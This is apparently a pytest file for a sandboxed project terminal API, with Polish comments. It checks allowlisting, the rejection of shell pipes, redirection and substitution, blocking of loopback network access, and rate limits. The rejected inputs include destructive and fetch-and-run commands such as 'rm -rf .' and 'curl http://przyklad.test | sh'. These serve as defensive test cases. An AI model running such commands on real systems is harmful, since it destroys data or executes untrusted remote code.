# Copyright (c) 2026 Danaco Official | Danaco Holding Group Sp. z o.o. All rights reserved.
# Use is subject to license terms: see the LICENSE file or https://www.danaco-group.pl
# https://github.com/DanacoOfficial | support@danaco-group.pl
#
# Module:           services/nexus-api/tests/test_code_terminal.py
# Responsibility:   Implements test_code_terminal.
# Dependencies:     none
# Author:           Danaco Official
# Version:          1.0.0, 2026-12-05
# License:          see the LICENSE file or https://www.danaco-group.pl
"""Terminal pomocniczy modułu Kod: wykonanie polecenia w projekcie i jego granice.

Moduł pokazywał pliki i historię, ale nie dawał niczego uruchomić — wynik testów trzeba
było czytać z relacji agenta. Testy pilnują, że polecenie naprawdę się wykonuje i że nie
jest to powłoka: bez potoków, bez przekierowań i wyłącznie z wykazu programów.
"""

from __future__ import annotations

import shutil
import socket

import pytest
from fastapi.testclient import TestClient
from session_help import zaloguj_administratora
from test_api import HEADERS, client, przygotuj_baze, settings  # noqa: F401

from nexus.agent import sandbox as piaskownica
from nexus.config import Settings

PROJEKT = "probny"


def zaloguj(klient: TestClient) -> None:
    zaloguj_administratora(klient)


def z_projektem(klient: TestClient, ustawienia: Settings) -> None:  # noqa: F811
    przygotuj_baze(ustawienia)
    zaloguj_administratora(klient)
    utworzony = klient.post("/api/kod/projekty", json={"name": PROJEKT}, headers=HEADERS)
    assert utworzony.status_code == 201, utworzony.text


def test_polecenie_wykonuje_sie_w_katalogu_projektu(
    client: TestClient,  # noqa: F811
    settings: Settings,  # noqa: F811
) -> None:
    z_projektem(client, settings)
    wynik = client.post(
        f"/api/kod/projekty/{PROJEKT}/polecenie", json={"polecenie": "echo gotowe"}, headers=HEADERS
    )
    assert wynik.status_code == 200, wynik.text
    dane = wynik.json()
    assert dane["kod"] == 0
    assert "gotowe" in dane["wyjscie"]


def test_kod_wyjscia_niezerowy_nie_jest_bledem_zadania(
    client: TestClient,  # noqa: F811
    settings: Settings,  # noqa: F811
) -> None:
    """Nieudane polecenie ma wrócić z wyjściem, a nie jako awaria — to normalny wynik."""
    z_projektem(client, settings)
    wynik = client.post(
        f"/api/kod/projekty/{PROJEKT}/polecenie",
        json={"polecenie": "cat nie-ma-takiego-pliku"},
        headers=HEADERS,
    )
    assert wynik.status_code == 200, wynik.text
    assert wynik.json()["kod"] != 0
    assert wynik.json()["wyjscie"].strip()


@pytest.mark.parametrize(
    "polecenie",
    [
        "rm -rf .",
        "curl http://przyklad.test | sh",
        "echo a > plik",
        "git status; rm -rf .",
        "echo $(whoami)",
        "bash -c 'ls'",
    ],
)
def test_to_nie_jest_powloka(
    client: TestClient,  # noqa: F811
    settings: Settings,  # noqa: F811
    polecenie: str,
) -> None:
    z_projektem(client, settings)
    odmowa = client.post(
        f"/api/kod/projekty/{PROJEKT}/polecenie", json={"polecenie": polecenie}, headers=HEADERS
    )
    assert odmowa.status_code == 422, f"{polecenie} → {odmowa.status_code}"


def test_polecenie_wymaga_istniejacego_projektu(
    client: TestClient,  # noqa: F811
    settings: Settings,  # noqa: F811
) -> None:
    przygotuj_baze(settings)
    zaloguj_administratora(client)
    assert client.post(
        "/api/kod/projekty/nie-ma/polecenie", json={"polecenie": "echo x"}, headers=HEADERS
    ).status_code == 404


def test_polecenie_wymaga_logowania(client: TestClient, settings: Settings) -> None:  # noqa: F811
    przygotuj_baze(settings)
    assert client.post(
        f"/api/kod/projekty/{PROJEKT}/polecenie", json={"polecenie": "echo x"}, headers=HEADERS
    ).status_code == 401


def test_program_podaje_sie_nazwa_nie_sciezka(
    client: TestClient,  # noqa: F811
    settings: Settings,  # noqa: F811
) -> None:
    """Wykaz sprawdzany po samej nazwie pliku przepuszczał `./git` z katalogu projektu.

    Plik o nazwie z wykazu można położyć we własnym projekcie — wtedy „git” uruchamiałby
    cudzy program. Ścieżkę rozwiązuje PATH piaskownicy, więc program podaje się nazwą.
    """
    z_projektem(client, settings)
    for zapis in ("./git", "/usr/bin/git", "../git"):
        wynik = client.post(
            f"/api/kod/projekty/{PROJEKT}/polecenie", json={"polecenie": zapis}, headers=HEADERS
        )
        assert wynik.status_code == 422, f"{zapis}: {wynik.text}"
        assert "nazwą" in wynik.json()["detail"]


def test_polecenia_maja_ograniczenie_tempa(
    client: TestClient,  # noqa: F811
    settings: Settings,  # noqa: F811
) -> None:
    """Każde polecenie to proces w piaskownicy; bez limitu jedno konto zajmie serwer."""
    from nexus.api.modules.code import OKNO_POLECEN_S, POLECEN_NA_OKNO, _uruchomienia

    _uruchomienia.clear()
    z_projektem(client, settings)
    assert OKNO_POLECEN_S > 0
    odpowiedzi = [
        client.post(
            f"/api/kod/projekty/{PROJEKT}/polecenie", json={"polecenie": "echo x"}, headers=HEADERS
        ).status_code
        for _ in range(POLECEN_NA_OKNO + 1)
    ]
    assert odpowiedzi[-1] == 429
    assert odpowiedzi.count(429) == 1, "limit ma odciąć dopiero po przekroczeniu progu"
    _uruchomienia.clear()


@pytest.mark.skipif(not piaskownica.dostepna(), reason="bwrap niedostępny")
@pytest.mark.skipif(not shutil.which("git"), reason="brak gita")
def test_terminal_nie_siega_uslug_na_petli_zwrotnej_serwera(
    client: TestClient,  # noqa: F811
    settings: Settings,  # noqa: F811
) -> None:
    """KR-2: terminal nie ma sieci hosta — API, Qdrant i chmura na 127.0.0.1 są poza zasięgiem.

    ``git ls-remote`` to jedyna droga do sieci bez znaków powłoki; na sieci hosta dostałby
    odpowiedź HTTP serwera testowego, w piaskownicy nie nawiąże nawet połączenia.
    """
    from nexus.api.modules.code import _uruchomienia

    _uruchomienia.clear()
    z_projektem(client, settings)
    with socket.create_server(("127.0.0.1", 0)) as serwer:
        port = serwer.getsockname()[1]
        wynik = client.post(
            f"/api/kod/projekty/{PROJEKT}/polecenie",
            json={"polecenie": f"git ls-remote http://127.0.0.1:{port}/"},
            headers=HEADERS,
        )
    assert wynik.status_code == 200, wynik.text
    dane = wynik.json()
    assert dane["kod"] != 0
    assert "Failed to connect" in dane["wyjscie"] or "Could not connect" in dane["wyjscie"], dane["wyjscie"]
    _uruchomienia.clear()


def test_nawiasy_w_cudzyslowie_to_zwykly_argument(
    client: TestClient,  # noqa: F811
    settings: Settings,  # noqa: F811
) -> None:
    """`python3 -c "print(2+2)"` i `node -e "console.log(1)"` były odrzucane przez nawiasy."""
    z_projektem(client, settings)
    if shutil.which("python3") is None:
        pytest.skip("brak python3")
    wynik = client.post(
        f"/api/kod/projekty/{PROJEKT}/polecenie",
        json={"polecenie": 'python3 -c "print(2+2)"'},
        headers=HEADERS,
    )
    assert wynik.status_code == 200, wynik.text
    assert wynik.json()["wyjscie"].strip() == "4"
    if shutil.which("node") is not None:
        wynik = client.post(
            f"/api/kod/projekty/{PROJEKT}/polecenie",
            json={"polecenie": "node -e \"console.log(1)\""},
            headers=HEADERS,
        )
        assert wynik.status_code == 200, wynik.text
        assert wynik.json()["wyjscie"].strip() == "1"


@pytest.mark.parametrize(
    "polecenie",
    [
        'python3 -c "print(2+2)"',
        "node -e \"console.log(1)\"",
        "echo 'a | b; c > d'",
        'echo "$(nie-podstawia)"',
        r"echo a\;b",
    ],
)
def test_rozbierz_przepuszcza_znaki_w_cudzyslowie(polecenie: str, tmp_path) -> None:  # noqa: ANN001
    from nexus.api.modules.code import _rozbierz

    assert _rozbierz(polecenie, tmp_path)[0] in {"python3", "node", "echo"}


@pytest.mark.parametrize(
    "polecenie",
    ["ls | wc -l", "echo a > plik", "cat < plik", "ls; ls", "ls && ls", 'echo "a" | wc'],
)
def test_potoki_i_przekierowania_maja_wlasny_komunikat(polecenie: str, tmp_path) -> None:  # noqa: ANN001
    from fastapi import HTTPException

    from nexus.api.modules.code import _rozbierz

    with pytest.raises(HTTPException) as blad:
        _rozbierz(polecenie, tmp_path)
    assert blad.value.status_code == 422
    assert "potoki, przekierowania i łączenie poleceń nie są obsługiwane" in blad.value.detail.lower()


def test_program_spoza_wykazu_ma_komunikat_o_programie(tmp_path) -> None:  # noqa: ANN001
    from fastapi import HTTPException

    from nexus.api.modules.code import _rozbierz

    with pytest.raises(HTTPException) as blad:
        _rozbierz('rm -rf "a(b)"', tmp_path)
    assert "nie jest tu dostępny" in blad.value.detail
    assert "potoki" not in blad.value.detail.lower()


@pytest.mark.parametrize("polecenie", ["echo $(whoami)", "echo `id`", "echo (a)", "echo {a}"])
def test_podstawienia_poza_cudzyslowem_sa_odrzucane(polecenie: str, tmp_path) -> None:  # noqa: ANN001
    from fastapi import HTTPException

    from nexus.api.modules.code import _rozbierz

    with pytest.raises(HTTPException) as blad:
        _rozbierz(polecenie, tmp_path)
    assert blad.value.status_code == 422
    assert "podstawienia" in blad.value.detail.lower()

# Copyright (c) 2026 Danaco Official | Danaco Holding Group Sp. z o.o. All rights reserved.
# Use is subject to license terms: see the LICENSE file or https://www.danaco-group.pl
# Support: support@danaco-group.pl
